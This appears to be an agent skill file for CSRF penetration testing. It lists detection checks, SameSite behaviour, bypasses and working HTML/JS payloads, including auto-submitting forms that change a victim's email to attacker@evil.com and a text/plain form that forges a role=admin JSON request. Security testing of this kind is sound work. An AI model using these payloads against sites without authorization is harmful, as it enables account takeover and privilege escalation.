---
name: cross-site-request-forgery
description: "CSRF testing. Use when a state-changing request relies on cookies alone (no CSRF token, or a token/SameSite that can be bypassed)."
metadata:
  user-invocable: "true"
---

# Cross-Site Request Forgery (CSRF)

## Shortcut
Find a state-changing request (change email/password, transfer, role). Remove the CSRF token and resend — if it still works, it's CSRF. Build an auto-submitting HTML form (or `<img>` for GET) hosted off-site; the victim's cookies ride along. For JSON endpoints, send `text/plain` to dodge preflight or craft valid JSON from a form.

## Detection
- Drop/blank the CSRF token -> request still succeeds = vulnerable.
- Look at the login cookie's `SameSite`:
  `None`: sent everywhere. `Lax`: only when the whole page goes there with GET. `Strict`: never from another site.
  Absent: Chrome treats it as Lax, but for 2 minutes after the cookie was set also sends it with a form POST (a login page that renews it helps). Firefox and Safari have no such default: test there.
- A login by a header (`Authorization: Bearer`) has no CSRF.
- Good targets: mail or password change, adding a login key or an outside account (OAuth callback without `state`), invites, roles.

## Payloads
GET (`<img>` needs SameSite=None; the second line also works with Lax):
```html
<img src="https://target/api/setemail?email=you2@example.com">
<script>location="https://target/api/setemail?email=you2@example.com"</script>
```
POST auto-submit:
```html
<form id=f action="https://target/api/email" method="POST">
 <input type="hidden" name="email" value="attacker@evil.com"></form>
<script>f.submit()</script>
```
JSON via form (sends valid JSON, no preflight):
```html
<form action="https://target/api/role" enctype="text/plain" method="POST">
 <input name='{"role":"admin","x":"' value='"}'></form>   <!-- {"role":"admin","x":"="} -->
```
Without any Content-Type (no preflight), for servers that parse the body anyway:
```js
fetch("https://target/api/role",{method:"POST",mode:"no-cors",credentials:"include",body:new Blob(['{"role":"admin"}'])})
```
Multipart with file upload: build a `File` via `DataTransfer` and `.submit()`.

## Bypasses
- Token only checked on POST -> switch to GET.
- Token only validated if present -> omit the param entirely.
- Token not tied to the user / duplicated in a cookie -> use your own token or set the cookie (cookie-jar/subdomain injection).
- Referer check only if header present -> suppress it: `<meta name="referrer" content="no-referrer">`.
- SameSite=Lax -> a top-level GET, also as `GET ...?_method=POST`, or a POST with `_method=PUT` (Rails, Laravel, Symfony). Any subdomain of the same site counts as same-site: an XSS there is enough.

## Escalation & Impact
- Change victim's email/password -> account takeover. Change role/permissions -> privesc. Transfer funds/post content -> integrity.

## Proof
- Your page on another site, opened in a browser that is logged in as a test account, and the changed value after it. Name the browser.

## Do not report
- Only curl without the token: that shows the token isn't checked, not that a browser sends the cookie.
- Login and logout, a 200 that says "invalid token", changes without value (language, theme).

## Tools
- Burp "Generate CSRF PoC" (Engagement tools), [XSRFProbe](https://github.com/0xInfection/XSRFProbe).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Cross-Site%20Request%20Forgery
- https://portswigger.net/web-security/csrf
